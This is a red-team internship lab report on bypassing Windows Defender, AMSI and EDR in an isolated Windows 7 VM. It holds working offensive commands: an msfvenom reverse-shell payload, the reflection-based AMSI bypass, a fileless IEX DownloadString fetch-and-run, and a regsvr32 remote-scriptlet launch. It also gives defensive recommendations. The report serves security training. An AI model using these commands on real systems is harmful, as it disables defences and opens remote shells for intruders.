# 🕵️ Week 09 — AV / EDR Evasion & Defensive Bypassing

**Intern:** Ali Ahsan | **Roll No:** CSI-B1-427
**Program:** Cyberstar Cybersecurity Red Teaming Internship
**Instructor:** Umar Niaz
**Date:** 04 May 2026
**Target:** Windows 7 (isolated lab VM)

---

## 📌 Overview

This week focused on bypassing modern defensive controls — Windows Defender, AMSI, and basic EDR solutions — through payload obfuscation, in-memory execution, Living-off-the-Land techniques, and process injection.

---

## 🧪 Tasks Covered

### Task 01 — Payload Obfuscation & Signature Evasion

**Baseline payload (msfvenom):**
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<kali> LPORT=4444 -f exe -o shell.exe
```

**Encoded with Shikata-ga-nai (5 iterations):**
```bash
msfvenom ... -e x86/shikata_ga_nai -i 5 -o encoded_payload.exe
```

**UPX packing:**
```bash
upx --best shell.exe -o packed_payload.exe
```

**Detection Comparison:**

| Variant | File Size | Result |
|---------|-----------|--------|
| Raw shell.exe | 7,680 bytes | Detected but executed — Meterpreter session opened ✅ |
| encoded_payload.exe | 7,680 bytes | Crashed (x86/x64 arch mismatch) |
| packed_payload.exe | 2,560 bytes | Crashed (execution failed) |

### Task 02 — Bypassing AMSI

**Classic .NET reflection AMSI bypass:**
```powershell
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
# Result: AMSI BYPASS SUCCESS
```

**In-memory script execution (fileless):**
```powershell
IEX (New-Object Net.WebClient).DownloadString('http://<IP>/script.ps1')
```

Used **Invoke-Obfuscation** for multi-layer obfuscation: String → Encoding → Export.

### Task 03 — LOLBAS (Living Off the Land)

Abused trusted Windows binaries already signed by Microsoft:

- **certutil.exe** — file download (now blocked by Defender on modern systems)
- **regsvr32.exe (Squiblydoo)** — remote SCT scriptlet execution with no disk write:
```bash
regsvr32 /s /n /u /i:http://<kali>/payload.sct scrobj.dll
```

### Task 04 — Process Injection & Hollowing

Injected malicious code into `notepad.exe` memory space:
- Inspected baseline with **System Informer** (Process Hacker fork)
- Post-injection: sharp jump in thread cycles delta confirmed successful injection
- APIs involved: `VirtualAllocEx`, `WriteProcessMemory`, `CreateRemoteThread`

---

## 📊 AMSI Bypass Summary

| Step | Detail |
|------|--------|
| Bypass Command | `.NET reflection → amsiInitFailed = true` |
| Result | AMSI disabled for current session |
| Follow-up | `IEX DownloadString(...)` ran fully in memory |

---

## 🛡️ Security Recommendations

- **Enable PowerShell Script Block Logging** (Event ID 4104)
- **Forward AMSI events to SIEM** — bypass attempt = high-fidelity alert
- **AppLocker** — restrict certutil, mshta, regsvr32 from unusual parent processes
- **Constrained Language Mode + WDAC** — block unsigned binaries
- **Network egress controls** — limit outbound HTTP from end-user hosts

---

## 🛠️ Tools Used

`msfvenom` · `Metasploit` · `UPX` · `Invoke-Obfuscation` · `Regsvr32` · `System Informer`

---

## ⚠️ Disclaimer

> Performed in an **authorized lab environment** using an isolated Windows 7 VM. For educational purposes only.
